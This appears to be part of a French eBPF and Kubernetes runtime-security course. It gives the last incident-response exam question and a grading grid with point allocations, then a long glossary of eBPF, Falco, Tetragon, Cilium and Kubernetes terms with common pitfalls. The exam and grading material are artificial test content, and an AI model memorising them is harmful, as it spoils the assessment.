**Question 4 — Audit, communication et amélioration (4 points).** Listez le dossier de preuves minimal à conserver pour un audit DORA/NIS2 et pour la direction des risques, avec source, horodatage UTC et intégrité. Rédigez le plan de communication (qui, quand, quoi) et deux actions correctives prioritaires avec indicateur de succès. Indiquez ce que vous diriez de la fiabilité de la détection et des pertes d'événements, sans surinterpréter les métriques.

**Rendus attendus.** Un rapport structuré de 3 à 5 pages maximum sous `/exam/rendu/incident/rapport.md`, avec chronologie, décisions, preuves et limites. Les réponses purement descriptives sans priorisation ni preuve sont peu créditées. Le corrigé détaillé, les attendus par question et les pièges de notation sont dans l'**annexe E**.

<details><summary>Grille de notation et renvoi au corrigé</summary>

Le corrigé complet se trouve en **annexe E** (hors de ce sujet). Cette grille rappelle uniquement la répartition des points et les critères généraux.

- **Question 1 (6 pts)** : conversion UTC et incertitudes (2), chronologie et rattachement ATT&CK (2), distinction confirmations/doublons/manques et impact (2).
- **Question 2 (6 pts)** : préservation des preuves et ordre des actions (2), confinement gradué et révocation du jeton (2), justification des refus, décisions et journal UTC (2).
- **Question 3 (4 pts)** : logique de corrélation et clés stables (2), limites et mitigations (2).
- **Question 4 (4 pts)** : dossier de preuves et communication (2), actions correctives, indicateurs et prudence sur les métriques (2).
- **Partie 1** : 10 questions × 2 points ; **Partie 2** : 5 exercices × 12 points ; **Partie 3** : 20 points. Total 100, seuil 67.

Les réponses aux exercices pratiques sont évaluées sur les preuves et les tests positifs/négatifs, pas sur la seule présence d'un outil. Toute action destructive non autorisée ou tout secret réel exposé peut être signalé et pénalisé selon les règles de l'épreuve.

</details>

# Annexe A — Glossaire

Ce glossaire reprend les termes employés dans les modules 00 à 09 et les complète par les notions nécessaires à la lecture des TP, de l'examen et des annexes. Les définitions décrivent le comportement attendu dans le cadre du cours ; les noms d'options, de champs et de hooks évoluent selon les versions du noyau, des distributions et des outils : vérifiez toujours la documentation de la version installée.

> **Mode d'emploi**
> Chaque ligne oppose une définition précise à un **piège ou une confusion fréquente**. En revue de risque comme en entretien, savoir nommer le piège vaut souvent plus que réciter la définition. Les termes sont regroupés par thème, puis un index alphabétique renvoie aux notions clés.

## A.1 Fondations eBPF et noyau

| Terme | Définition précise | Piège ou confusion |
|---|---|---|
| **eBPF** | Modèle d'exécution de programmes 64 bits chargés dans le noyau Linux, vérifiés avant exécution, éventuellement JIT-compilés et attachés à un hook. Un programme lit le contexte, appelle des helpers autorisés, manipule des maps et peut, selon le type, modifier un paquet ou une décision. | Ce n'est ni un langage source unique ni un module noyau classique : le code doit respecter les contraintes du verifier et les helpers du type de programme. « eBPF est gratuit » est faux : le coût dépend du hook et de la fréquence. |
| **Mode noyau / mode utilisateur** | Le programme eBPF s'exécute dans le noyau, au point du hook ; l'agent en espace utilisateur charge, attache, configure, consomme les événements et décide de l'export. | Un agent arrêté ne signifie pas qu'un programme épinglé a disparu ; inversement, un programme non épinglé est détaché quand plus aucun descripteur ne le référence. |
| **Helper BPF** | Fonction noyau exposée aux programmes eBPF (lecture de contexte, map, temps, aléa, envoi dans un ring buffer, etc.), autorisée selon le type de programme et la version du noyau. | Tous les helpers ne sont pas disponibles partout : un helper valide sur un kprobe peut être refusé sur un autre type de programme. |
| **Verifier** | Analyse statique du noyau au chargement qui prouve la sûreté mémoire, les bornes de boucles, la validité des pointeurs, les accès aux maps et la conformité aux helpers. Il rejette le programme en cas de doute. | Il garantit la sûreté d'exécution du programme, pas la justesse de la règle de détection, ni l'absence de faux positifs, ni un coût acceptable. Un rejet du verifier n'est pas un bug de sécurité mais un refus de chargement. |
| **JIT** | *Just-In-Time* : traduction du bytecode eBPF en code machine natif exécuté dans le noyau. | Le JIT réduit le coût d'exécution du programme, mais n'annule ni le coût du hook, ni celui du transport vers l'utilisateur, ni la contention sur les maps. |
| **BTF** | *BPF Type Format* : format compact décrivant les types du noyau, exposé sous `/sys/kernel/btf/vmlinux` quand le noyau est compilé avec `CONFIG_DEBUG_INFO_BTF`. Il sert à CO-RE, à `bpftool btf` et à certains probes modernes. | BTF n'est pas un jeu complet de symboles ni du DWARF ; son absence bloque CO-RE, `fentry`/`fexit` et la sonde `modern_ebpf` de Falco. Un BTF présent ne garantit pas la présence d'un hook donné. |
| **CO-RE** | *Compile Once, Run Everywhere* : compilation avec des relocations d'accès aux types ; libbpf résout les offsets réels au chargement à partir du BTF de la machine cible. | CO-RE adapte les offsets de structures, pas l'existence d'un symbole, la signature d'une fonction, les helpers disponibles ou la sémantique d'un hook. Un kprobe sur une fonction supprimée ou inlinée échoue même avec CO-RE. |
| **vmlinux.h** | En-tête C généré depuis le BTF (`bpftool btf dump file /sys/kernel/btf/vmlinux format c`) décrivant les types du noyau pour compiler un programme CO-RE. | Ne le versionnez pas comme un en-tête portable universel : régénérez-le pour le noyau de build et testez le chargement sur chaque noyau cible. |
| **libbpf** | Bibliothèque C de référence pour charger, relocaliser, attacher et manipuler les objets eBPF et leurs maps. | Ce n'est pas un framework de règles : c'est une brique de chargement et d'API. Les erreurs de chargement CO-RE ou de verifier remontent souvent par ses journaux. |
| **bpftool** | Outil de diagnostic et d'administration en ligne de commande : programmes, maps, liens, BTF, features, cgroup, réseau. | Ses commandes de suppression sont dangereuses : `bpftool prog list` peut afficher les programmes de Cilium, Falco, Tetragon ou du réseau de l'hôte. Ne supprimez que ce que vous avez chargé. |
| **Map** | Structure de données partagée entre le noyau et l'utilisateur, ou entre programmes : `ARRAY`, `HASH`, `PERCPU_*`, `LRU_HASH`, `RINGBUF`, `PERF_EVENT_ARRAY`, `PROG_ARRAY`, maps de maps, etc. | Une map n'est pas une base de données persistante : sa durée de vie suit ses références ou son épingle dans `bpffs` (`/sys/fs/bpf`). Une map non bornée ou à clés uniques croît et consomme la mémoire noyau. |
| **Map per-CPU** | Map dont chaque CPU possède sa propre copie logique (`PERCPU_ARRAY`, `PERCPU_HASH`), ce qui réduit la contention en écriture. | L'agent doit agréger les valeurs de tous les CPU ; une lecture d'une seule entrée par CPU ne donne pas le total. |
| **Map LRU** | Map à éviction du moins récemment utilisé (`LRU_HASH`), utile pour suivre des flux ou des sockets. | L'éviction est silencieuse : une entrée ancienne peut disparaître avant sa fin ; ne l'utilisez pas comme journal d'audit. |
| **Map ring buffer** | Map `BPF_MAP_TYPE_RINGBUF` (noyau 5.8+) : file circulaire partagée multi-producteurs, consommée en espace utilisateur par `mmap`. | Sa taille doit être une puissance de 2 ; elle n'est pas infinie. Si le producteur va plus vite que le consommateur, des événements sont perdus sans rejeu. |
| **Perf buffer** | `BPF_MAP_TYPE_PERF_EVENT_ARRAY` : ancien mécanisme de transport d'événements par buffer et par CPU, consommé via perf events. | Contrairement au ring buffer partagé, il implique des copies et réveils par CPU ; il reste présent dans des outils historiques et des versions anciennes. |
| **Événement perdu (drops)** | Écart entre événements produits dans le noyau et événements reçus par l'agent, quand le buffer est plein, l'agent trop lent ou le CPU saturé. | Une alerte absente ne prouve pas une activité absente : vérifiez les compteurs de pertes et la santé de l'agent avant de conclure. |
| **Pile BPF** | Espace de pile limité (512 octets par programme) pour les variables locales d'un programme eBPF. | Les grosses structures doivent résider dans des maps ou être lues champ par champ ; dépasser la pile fait rejeter le programme. |
| **Boucle bornée** | Boucle dont le verifier peut prouver la borne supérieure ; autorisée depuis Linux 5.3. | Une borne dépendant d'une donnée utilisateur ou non vérifiable fait échouer le chargement ; avant 5.3, il fallait dérouler la boucle. |
| **Tail call** | Chaînage de programmes eBPF via une `PROG_ARRAY` pour dépasser la taille d'un programme. | Profondeur limitée et coût de chaînage ; un tail call ne simplifie pas la logique de filtrage et peut compliquer le débogage. |
| **BPF token** | Mécanisme (noyau 6.9+) permettant à un démon de déléguer un droit de chargement eBPF contrôlé à un conteneur, avec un périmètre de programmes et de maps. | Ce n'est pas une suppression des privilèges : le démon délégant reste une composante critique et le token doit être restreint et audité. |
| **`unprivileged_bpf_disabled`** | Sysctl `/proc/sys/kernel/unprivileged_bpf_disabled` : `0` autorise eBPF non privilégié, `1` l'interdit, `2` l'interdit définitivement jusqu'au redémarrage. | Sur un hôte durci, `2` est attendu. Un `0` augmente la surface d'attaque de bugs du verifier et du noyau ; ce n'est pas un simple réglage de performance. |
| **Capacités (`CAP_*`)** | Unités de privilège noyau : `CAP_BPF` pour le chargement et les maps (noyau 5.8+), `CAP_PERFMON` pour de nombreuses sondes et événements, `CAP_NET_ADMIN` pour XDP/tc et certaines opérations réseau, `CAP_SYS_ADMIN` pour l'ancien régime et de nombreux cas résiduels. | Ces capacités ne sont pas interchangeables selon la version du noyau ; un conteneur avec `CAP_SYS_ADMIN` ou `CAP_BPF`+`CAP_NET_ADMIN` est un composant de confiance de l'hôte. |
| **Cgroup v2** | Hiérarchie unique de contrôle de processus (CPU, mémoire, I/O, etc.) utilisée par les hooks eBPF cgroup et par Kubernetes pour rattacher les conteneurs. | Un kprobe classique voit tout l'hôte : le rattachement cgroup ne filtre que si le programme ou le hook l'implémente explicitement. |
| **Cgroup ID** | Identifiant du cgroup v2 (numéro d'inode) retourné par `bpf_get_current_cgroup_id()`. | Il n'est pas lisible directement comme un nom de pod ; il faut le résoudre via `/proc/<pid>/cgroup`, le runtime ou Kubernetes, et un cgroup recréé change d'identifiant. |
| **PID / TID / TGID** | PID : identifiant du processus (thread group) dans le namespace courant ; TID : identifiant de thread ; TGID : groupe de threads. `bpf_get_current_pid_tgid()` renvoie les deux. | Le PID dans un namespace de conteneur n'est pas le PID hôte ; un PID peut être réutilisé après la mort du processus. Utilisez aussi l'heure de démarrage ou un `exec_id`. |
| **Comm** | Nom court du processus (15 caractères) stocké dans la tâche noyau. | Tronqué à 15 caractères, modifiable par l'utilisateur et pas nécessairement le binaire exécuté ; au moment de `sys_enter_execve`, `comm` est encore souvent celui du shell parent. |
| **LSM** | *Linux Security Module* : framework de hooks de contrôle d'accès du noyau (`file_open`, `bprm_check_security`, etc.), utilisable en eBPF si `CONFIG_BPF_LSM` et `lsm=...,bpf` sont actifs. | Tous les hooks LSM ne sont pas disponibles en eBPF ni tous en `fmod_ret` pour refuser une opération ; la sémantique de retour diffère d'un kprobe. |

## A.2 Hooks, sondes et outils d'observation

| Terme | Définition précise | Piège ou confusion |
|---|---|---|
| **Hook** | Point d'insertion du noyau (ou d'un binaire utilisateur pour uprobe) où le programme eBPF s'exécute : tracepoint, kprobe, uprobe, fentry/fexit, LSM, cgroup, XDP, tc, perf event, etc. | Le choix du hook est la première décision de coût et de stabilité : un tracepoint stable n'a pas la même précision qu'un kprobe, et un hook chaud s'exécute à chaque occurrence même si le filtre rejette. |
| **Tracepoint** | Point de trace déclaré par le noyau, avec un format stable exposé dans tracefs (par exemple `sched:sched_process_exec`, `syscalls:sys_enter_openat`, `sock:inet_sock_set_state`). | Plus stable qu'un kprobe mais moins riche : seuls les champs du tracepoint sont exposés ; le nom du tracepoint et ses champs peuvent évoluer entre versions. |
| **Raw tracepoint** | Type de programme `BPF_PROG_TYPE_RAW_TRACEPOINT` donnant accès aux arguments bruts d'un tracepoint noyau. | Le format des arguments est lié au noyau et moins lisible qu'un tracepoint classique. |
| **Kprobe / kretprobe** | Sonde dynamique sur l'entrée (`kprobe`) ou le retour (`kretprobe`) d'une fonction noyau identifiée par son symbole (`tcp_connect`, `security_file_permission`, etc.). | Symbole privé, potentiellement inliné, renommé ou absent selon l'architecture et la version ; coût plus élevé qu'un tracepoint ; `kallsyms` peut être restreint. |
| **Fentry / fexit** | Programme `BPF_PROG_TYPE_TRACING` attaché à l'entrée ou à la sortie d'une fonction noyau via BTF (noyau 5.5+), alternative moderne aux kprobes. | Nécessite BTF et les options noyau adaptées ; ne remplace pas un hook sur une fonction absente ou sur une sémantique qui n'existe pas dans le BTF. |
| **Uprobe / uretprobe** | Sonde sur l'entrée ou le retour d'une fonction d'espace utilisateur, dans un binaire ou une bibliothèque partagée. | Il faut le bon binaire, le bon symbole ou offset ; les symboles supprimés, les binaires statiques et les runtimes JIT (JVM, Node, V8) compliquent le ciblage. |
| **XDP** | *eXpress Data Path* : programme eBPF exécuté très tôt sur le paquet, avant l'allocation du `skb` complet, pour filtrage, délestage ou redirection. | Mode natif rapide mais dépendant du pilote ; le mode générique est plus lent. Peu adapté à l'audit applicatif, car il ne voit pas les processus ni les fichiers. |
| **TC / TCX** | *Traffic Control* : attachement eBPF sur ingress/egress d'une interface, pour politique réseau, comptage ou mirroring. | Nécessite `CAP_NET_ADMIN` ; périmètre par interface et par direction ; ne remplace pas une politique L7. |
| **Cgroup (hooks)** | Types de programmes `CGROUP_*` attachés à un cgroup v2 pour filtrer ou observer sockets, connexions, créations de sockets, etc., avec une portée par hiérarchie. | La portée cgroup ne s'applique qu'aux hooks compatibles ; un kprobe classique au même endroit voit tout l'hôte. |
| **Perf event** | Type de programme `BPF_PROG_TYPE_PERF_EVENT` déclenché par un événement perf (échantillonnage CPU, compteur, etc.). | La fréquence d'échantillonnage et le biais d'échantillonnage déterminent ce que l'on voit ; ce n'est pas un traçage exhaustif de tous les événements. |
| **Traçage vs détection** | Le traçage collecte des événements ou des mesures ; la détection applique une règle ou un sélecteur pour qualifier un comportement et décider d'alerter. | Un événement brut n'est pas une alerte ; une règle Falco n'est pas un blocage ; une politique Tetragon `Post` n'est pas un enforcement. |
| **`bpftrace`** | Langage de scripts à sondes eBPF pour l'exploration, les compteurs et les histogrammes, avec syntaxe `probe /filtre/ { action }`, variables intégrées (`pid`, `comm`, `args`) et maps `@`. | Syntaxe et helpers dépendent de la version ; son coût de démarrage n'est pas le coût en régime établi ; un `printf` par événement mesure surtout le transport et le terminal. |
| **BCC** | *BPF Compiler Collection* : bibliothèque et collection d'outils prêts à l'emploi (`execsnoop`, `opensnoop`, `runqlat`, `tcpconnect`, `tcplife`, etc.), souvent sous `/usr/share/bcc/tools`. | Les outils et chemins d'installation varient selon la distribution ; certains outils ne voient pas le loopback ou nécessitent des symboles ; un outil BCC non filtré peut être très bruyant. |
| **Cardinalité** | Nombre de combinaisons distinctes de labels d'une métrique ou de clés d'agrégation. | Mettre `pid`, `fd.name` ou une adresse IP en label Prometheus fait exploser le stockage et les requêtes ; agrégez par service, conteneur, code retour ou chemin normalisé. |
| **Sampling** | Ne traiter qu'un échantillon des événements ou des appels pour réduire le coût. | Acceptable pour des événements fréquents et non critiques ; dangereux pour un événement rare de sécurité (exécution d'un binaire interdit, lecture de jeton) où l'échantillon peut rater l'unique occurrence. |
| **Histogramme / percentiles** | Agrégation par tranches ou calcul de p50/p99/p99.9 pour représenter une distribution de latence. | Une moyenne masque la queue ; un p99 dégradé peut être invisible sur un tableau de bord moyenne alors qu'il touche les ordres. |

## A.3 Falco

| Terme | Définition précise | Piège ou confusion |
|---|---|---|
| **Falco** | Moteur de détection comportementale runtime : sonde noyau pour les événements, enrichissement processus/conteneur/Kubernetes, évaluation de règles YAML et émission d'alertes. | Falco **détecte et alerte** ; il ne bloque pas l'action par défaut. Le blocage exige un autre mécanisme (Talon, Tetragon, LSM, politique réseau, admission). |
| **Driver / probe Falco** | Composant qui collecte les événements noyau : `modern_ebpf` (sonde eBPF CO-RE intégrée au binaire), `kmod` (module noyau) ou `auto`. | Le driver n'est pas la règle : un mauvais driver donne des événements manquants ou un pod qui ne démarre pas, pas un faux positif de règle. |
| **`modern_ebpf`** | Sonde eBPF moderne compilée CO-RE et embarquée dans Falco, attachée aux tracepoints syscall et utilisant un ring buffer ; nécessite BTF et un noyau récent (généralement ≥ 5.8). | Ce n'est pas l'ancienne sonde eBPF compilée sur l'hôte avec les en-têtes du noyau, retirée des versions récentes ; vérifiez la compatibilité de version avec votre noyau. |
| **`kmod`** | Driver module noyau de Falco, plus compatible avec d'anciens noyaux mais nécessitant en-têtes et compilation/installation du module. | Il reste un repli de compatibilité ; ne l'imposez pas sur un noyau récent avec BTF sans raison documentée. |
| **Règle Falco** | Objet YAML avec `rule`, `condition`, `output`, `priority`, `desc`, et éventuellement `tags`, `exceptions`, `enabled`. | Le nom doit être unique ; désactiver une règle ou élargir une exception crée un angle mort. Une condition syntaxiquement valide peut être fonctionnellement trop large. |
| **Macro** | Condition nommée réutilisable (`spawned_process`, `container`, `open_read`, etc.), définie dans le ruleset ou localement. | Les macros par défaut n'existent que si le ruleset par défaut est chargé ; une macro maison mal testée peut exclure des événements inattendus. |
| **Liste** | Ensemble nommé de valeurs (`items`) utilisable dans une condition, par exemple des binaires ou des chemins. | Les listes sont évaluées au chargement ; une liste trop large (`proc.name in (allowed_bins)`) affaiblit la détection. |
| **Priorité Falco** | Niveau de sévérité : `emergency`, `alert`, `critical`, `error`, `warning`, `notice`, `informational`, `debug`. | Ce n'est pas un ordre d'exécution ; via `falco.priority`, c'est un seuil de chargement des règles. Baisser le seuil pour réduire le bruit peut supprimer des règles utiles. |
| **Exception Falco** | Bloc structuré (`name`, `fields`, `comps`, `values`) ajoutant implicitement `and not (...)` à la condition d'une règle. | Une exception est un trou de détection documenté. Sans nom explicite, champs stables, valeurs étroites, propriétaire, date de revue et test voisin, elle devient une dette de sécurité invisible. |
| **`falco.priority`** | Réglage de `falco.yaml` fixant le niveau minimum de règle chargée. | Avec `priority: notice`, les règles `informational` et `debug` ne sont pas chargées ; vérifiez ce que vous perdez avant de l'utiliser pour réduire le bruit. |
| **Falcosidekick** | Routeur d'alertes qui reçoit les événements Falco et les envoie vers Slack, PagerDuty, Elastic, Loki, webhook, etc. | Ce n'est ni un moteur de détection ni un bloqueur ; il transporte et formate. Un webhook non authentifié devient un point d'exfiltration. |
| **Falco Talon** | Moteur de réponse qui applique des actions (labels, cordon, suppression de pod, etc.) à partir des alertes, selon des règles dédiées. | Il n'est pas activé par défaut et n'est pas couvert par le TP ; toute action automatisée doit être testée, limitée et réversible. |
| **`syscall_event_drops`** | Mécanisme et compteurs de pertes d'événements de la sonde Falco (buffer plein, agent trop lent). | Un compteur à zéro sur un nœud ne prouve pas l'absence de perte sur les autres nœuds ni sur toutes les sources ; surveillez les pertes par nœud et la santé de l'export. |

## A.4 Tetragon et enforcement

| Terme | Définition précise | Piège ou confusion |
|---|---|---|
| **Tetragon** | Agent eBPF de Cilium pour l'observabilité et l'enforcement runtime : il attache des programmes à des hooks noyau et les pilote par des objets Kubernetes. | Ce n'est pas un moteur de règles textuel comme Falco : la logique de sélection est déclarée dans des CRD et exécutée dans le noyau. |
| **Agent Tetragon** | DaemonSet dans `kube-system` contenant le démon `tetragon`, qui charge les politiques, collecte et enrichit les événements, et les expose via gRPC, journaux et métriques. | Un agent privilégié sur chaque nœud : une politique trop large peut affecter tout l'hôte, pas seulement un pod. |
| **TracingPolicy** | CRD `cilium.io/v1alpha1` décrivant des hooks (kprobes, tracepoints, LSM, uprobes), des filtres et des actions. | Cluster-scoped par défaut : une politique sans sélecteur voit tous les processus de l'hôte ; une politique d'enforcement mal ciblée peut tuer un processus critique. |
| **TracingPolicyNamespaced** | Variante limitée à un namespace Kubernetes : l'agent n'applique la politique qu'aux workloads de ce namespace. | Ne cible pas un pod unique sans `podSelector`/`matchWorkloads`, ne couvre pas les processus hôte hors namespace, et un pod recréé change d'identité. |
| **Sélecteur Tetragon** | Bloc de filtrage : `matchArgs`, `matchBinaries`, `matchParentBinaries`, `matchPIDs`, `matchNamespaces`, `matchCapabilities`, `matchWorkloads`, `podSelector`, `hostSelector`, `containerSelector`, etc. | Plusieurs sélecteurs d'un même hook sont des OR court-circuités ; à l'intérieur d'un sélecteur, les filtres sont des AND. Un sélecteur sans filtre matche tout. |
| **Action Tetragon** | Effet appliqué quand le sélecteur matche : `Post`, `NoPost`, `Sigkill`, `Signal`, `Override`. | `Post` observe sans bloquer ; `Sigkill`/`Signal` n'annulent pas une opération déjà commencée ; `Override` dépend du hook et de la configuration noyau. |
| **`Post`** | Émet un événement sans modifier l'opération. | C'est le mode d'observation à privilégier avant tout enforcement ; sans action explicite, c'est aussi l'action par défaut. |
| **`NoPost`** | Filtre sans émettre d'événement. | Ne bloque rien ; utile pour une exclusion ou une combinaison d'actions, pas pour une preuve d'audit. |
| **`Sigkill`** | Envoie `SIGKILL` au processus courant de manière synchrone au moment du hook. | Termine le processus mais peut intervenir après un effet partiel ; ne remplace pas un refus LSM/`Override` quand il faut empêcher l'opération. |
| **`Signal`** | Envoie un signal choisi au processus courant (`argSig`, par exemple `15` pour SIGTERM ou `9` pour SIGKILL). | `SIGTERM` peut être intercepté ou ignoré ; `argSig: 9` équivaut à `Sigkill`. Le code de sortie observé peut être `143` (SIGTERM) ou `137` (SIGKILL). |
| **`Override`** | Remplace la valeur de retour de la fonction ou du hook (`argError`). | Nécessite un hook compatible : sur kprobe, `CONFIG_BPF_KPROBE_OVERRIDE` et fonctions injectables ; sur LSM `fmod_ret`, `argError` doit être non nul. Ne tue pas le processus et ne s'applique pas partout. |
| **`exec_id`** | Identifiant d'exécution attribué par Tetragon à un processus, plus stable qu'un PID pour corréler des événements. | Ce n'est pas un identifiant Kubernetes ; il reste local à l'agent et varie selon les versions et les redémarrages. |
| **Événement Tetragon** | Message structuré (`process_exec`, `process_exit`, `process_kprobe`, `process_lsm`, `process_tracepoint`, etc.) avec processus, parent, arguments, pod et horodatage. | Un événement n'est pas une alerte de politique : lisez `function`, `args` et `action`. Le format évolue selon la version. |
| **`tetra`** | CLI de lecture des événements et d'administration des politiques, souvent exécutée dans le conteneur `tetragon` ou depuis le poste. | `tetra getevents` lit le flux du démon local ; ce n'est pas une base de données historique. |
| **Kubernetes awareness (Tetragon)** | Enrichissement des événements avec namespace, pod, conteneur, labels ; filtrage par `podSelector`/`matchWorkloads` ; politiques par namespace. | Dépend du runtime, du cgroup et de la visibilité conteneur ; un processus hôte n'a pas de pod et un pod recréé change d'identité. |

## A.5 Cilium, Hubble et réseau

| Terme | Définition précise | Piège ou confusion |
|---|---|---|
| **Cilium** | CNI Kubernetes piloté par eBPF : datapath (tc/XDP, sockets), agent, politiques, identités, Hubble, option de remplacement de kube-proxy. | Ce n'est pas qu'un pare-feu de pods ni un simple remplacement de kube-proxy ; le CNI porte aussi l'identité, le service et une partie de la sécurité réseau. |
| **Datapath** | Chemin des paquets dans le nœud (veth, `tc`, routage/LB, interface) où Cilium attache ses programmes eBPF. | L3/L4 est filtré dans le noyau ; L7 n'est activé que sur les ports avec règles L7 et fait passer le trafic par un proxy. |
| **Identité Cilium** | Entier dérivé des labels d'un endpoint, utilisé comme principal de politique à la place de l'adresse IP. | Ce n'est pas une IP ; un label modifié crée une nouvelle identité, et deux pods avec les mêmes labels partagent la même identité. |
| **Endpoint Cilium** | Représentation d'un pod ou d'un processus géré par Cilium, avec IP, identité et état de politique. | Un pod `Running` n'a pas forcément un endpoint prêt ; vérifiez `kubectl get ciliumendpoints -A`. |
| **CiliumNetworkPolicy (CNP)** | Objet namespacé `cilium.io/v1alpha2` : allow-list L3/L4/L7/DNS/FQDN pour les endpoints d'un namespace. | Dès qu'un endpoint est sélectionné dans une direction, cette direction est en allow-list ; une règle absente est refusée. Les règles de plusieurs politiques se cumulent (union). |
| **CiliumClusterwideNetworkPolicy (CCNP)** | Variante cluster-scoped de CNP pour des règles transverses. | Une CCNP trop large peut couper tout le cluster ; réservez-la aux règles revues et limitées. |
| **Allow-list** | Modèle où seuls les flux explicitement autorisés passent ; sans sélection, un endpoint n'est pas isolé. | L'isolement vient du ciblage de l'endpoint et de la direction ; une politique qui sélectionne l'ingress ne restreint pas l'egress. |
| **Politique réseau Kubernetes (`NetworkPolicy`)** | Objet Kubernetes standard de filtrage L3/L4 par pods et namespaces, implémenté par le CNI. | Moins riche que CNP (pas d'identité Cilium, pas de L7/DNS natif) ; l'effet dépend du CNI et de la présence de politiques dans les deux directions ; `kubectl get networkpolicy` ne prouve pas l'application. |
| **L7 / FQDN** | Inspection applicative via proxy (HTTP, DNS, Kafka, etc.) et autorisation de noms via cache DNS (`toFQDNs`). | Nécessite que le trafic soit lisible (HTTP clair ou TLS terminé) et dévié par le proxy ; sur TLS non terminé, au mieux le SNI est visible. Le cache DNS suit les TTL : les refus peuvent être transitoires ou les fenêtres trop larges. |
| **Proxy DNS Cilium** | Intercepte les requêtes DNS vers les serveurs autorisés et applique `rules.dns.matchPattern`. | Une règle DNS n'autorise pas le trafic TCP vers l'IP résolue : il faut aussi une règle L3. Autoriser `*.` ou tous les types DNS ouvre un canal d'exfiltration. |
| **`kubeProxyReplacement`** | Option Cilium remplaçant kube-proxy par un load-balancing Services en eBPF. | Nécessite de fournir `k8sServiceHost`/`k8sServicePort` (sinon les pods ne joignent plus l'API) et de vérifier qu'aucun kube-proxy résiduel ne crée un double datapath. |
| **Chiffrement Cilium** | Chiffrement des flux pod-à-pod entre nœuds via WireGuard (interface `cilium_wg0`) ou IPsec (XFRM). | Ne chiffre pas à l'intérieur d'un nœud ni à la place de TLS applicatif ; réduit le MTU et ajoute du CPU ; WireGuard et IPsec ont des exigences de conformité et de diagnostic différentes. |
| **Cluster Mesh** | Fédération de clusters Cilium via un k/v store partagé : identités, Services globaux, politiques inter-clusters. | Les identités sont partagées mais les politiques restent à écrire dans les deux sens ; pièges de version, de latence et de labels identiques entre environnements. |
| **mTLS / SPIFFE** | Authentification mutuelle et identité de workload (SPIFFE/SVID) pour les services. | Distinct du chiffrement de lien WireGuard/IPsec : le chiffrement de transport ne prouve pas l'identité applicative ; vérifiez la disponibilité et l'édition de Cilium. |
| **Hubble** | Couche d'observabilité réseau de Cilium exposant les flux du datapath : identités, IP, ports, verdicts, DNS et L7 selon configuration. | Ne voit ni fichiers, ni processus, ni appels système, ni trafic hors datapath Cilium ; un flux vide peut venir d'un relay déconnecté, pas d'une absence de trafic. |
| **Hubble Relay** | Composant qui agrège les flux des agents Cilium de tous les nœuds et expose l'API/CLI Hubble. | Sans relay joignable, `hubble observe` peut ne voir qu'un nœud ou rien ; vérifiez `hubble status` et le port-forward. |
| **Verdict Hubble** | Décision observée sur un flux : `ALLOWED`, `DROPPED`, etc. | `DROPPED` est la preuve négative attendue d'une politique ; un `ALLOWED` ne prouve pas que l'application a répondu, seulement que le datapath a laissé passer le flux. |
| **Buffer Hubble** | Buffer fini de flux côté agent/relay. | En rafale, des flux peuvent être perdus ; Hubble n'est pas une archive. Échantillonnez le volume, conservez les drops et les segments sensibles, exportez vers un stockage à accès restreint. |

## A.6 Conteneurs, Kubernetes et identité

| Terme | Définition précise | Piège ou confusion |
|---|---|---|
| **OCI** | *Open Container Initiative* : spécifications ouvertes pour les images (`image-spec`) et l'exécution des conteneurs (`runtime-spec`), utilisées par containerd, CRI-O, Docker, etc. | Une image OCI ne définit pas la politique de sécurité runtime ; le runtime, les capacités, seccomp et Kubernetes déterminent les privilèges effectifs. |
| **Runtime de conteneur** | Composant qui exécute les conteneurs à partir d'images OCI (containerd, CRI-O, etc.) et expose l'API CRI à kubelet. | Le runtime est une source d'identité (conteneur, cgroup) et de journaux ; un pod supprimé détruit la couche inscriptible et souvent les journaux locaux. |
| **CRI / crictl** | *Container Runtime Interface* : API entre kubelet et le runtime ; `crictl` permet d'inspecter pods, conteneurs, images et journaux via CRI. | `crictl` doit pointer vers le bon endpoint de runtime ; sur kind, il faut souvent l'exécuter dans le nœud ou via `docker exec`. |
| **containerd / `ctr`** | Runtime de conteneurs et son CLI bas niveau `ctr`, utilisée avec un namespace (`-n k8s.io` pour Kubernetes). | `ctr` ne connaît pas les pods Kubernetes comme `crictl` ; utiliser le bon namespace et ne pas confondre les vues. |
| **Namespace Linux** | Cloisonnement noyau des PID, réseau, montage, utilisateur, IPC, etc. | Un namespace n'est pas une frontière de sécurité complète : les privilèges noyau, les nœuds et les DaemonSets restent partagés. |
| **Cgroup Kubernetes** | Chemin cgroup v2 d'un pod/conteneur (souvent `kubepods.slice/.../cri-containerd-<id>.scope`), exploitable pour corréler un événement noyau à un pod. | Le nom du pod n'est pas directement dans le cgroup ; il faut résoudre l'ID de conteneur via le runtime ou l'API Kubernetes. Un cgroup recréé change d'identifiant. |
| **Pod UID** | Identifiant unique et immuable d'un pod pendant sa vie, stocké dans `metadata.uid`. | Contrairement au nom du pod, il n'est pas recyclé lors d'une recréation ; c'est une meilleure clé de corrélation, à conserver avec l'horodatage. |
| **ServiceAccount** | Compte de service Kubernetes utilisé par les pods pour s'authentifier auprès de l'API ; un jeton est généralement projeté sous `/var/run/secrets/kubernetes.io/serviceaccount/token`. | Un jeton volé donne les droits du ServiceAccount ; un jeton de longue durée ou trop privilégié est une cible majeure. Ne le journalisez jamais en clair. |
| **RBAC** | *Role-Based Access Control* Kubernetes : Roles/ClusterRoles et RoleBindings/ClusterRoleBindings définissant les verbes autorisés sur les ressources. | Un ServiceAccount avec `get secrets` ou des droits larges transforme une compromission de pod en compromission de données ; vérifiez les bindings effectifs, pas seulement le nom du rôle. |
| **Admission** | Contrôleur qui accepte, modifie ou refuse une ressource avant son enregistrement dans l'API Kubernetes (Pod Security, politiques, webhooks). | L'admission empêche certaines configurations mais ne remplace pas la détection runtime : un pod conforme peut être compromis après démarrage. |
| **Pod Security Standards** | Profils Kubernetes `privileged`, `baseline`, `restricted` appliqués par labels de namespace ou admission. | `restricted` réduit fortement les privilèges mais ne bloque pas toutes les attaques applicatives ; un namespace sans label enforce n'est pas protégé. |
| **Seccomp** | Filtre d'appels système Linux (mode `filter` avec profils ou `RuntimeDefault`) restreignant les syscalls disponibles pour un processus. | eBPF et seccomp sont complémentaires : seccomp réduit la surface d'attaques, eBPF observe et peut détecter/enforcer ; un profil seccomp mal écrit casse l'application. |
| **Capacités (`capabilities` Kubernetes)** | Privilèges Linux accordés à un conteneur, exprimés en `securityContext.capabilities`. | Ajouter `SYS_ADMIN`, `BPF`, `NET_ADMIN` ou `SYS_PTRACE` rapproche le conteneur d'un accès hôte ; `privileged: true` donne presque tout. Un conteneur qui charge eBPF est un composant de confiance de l'hôte. |
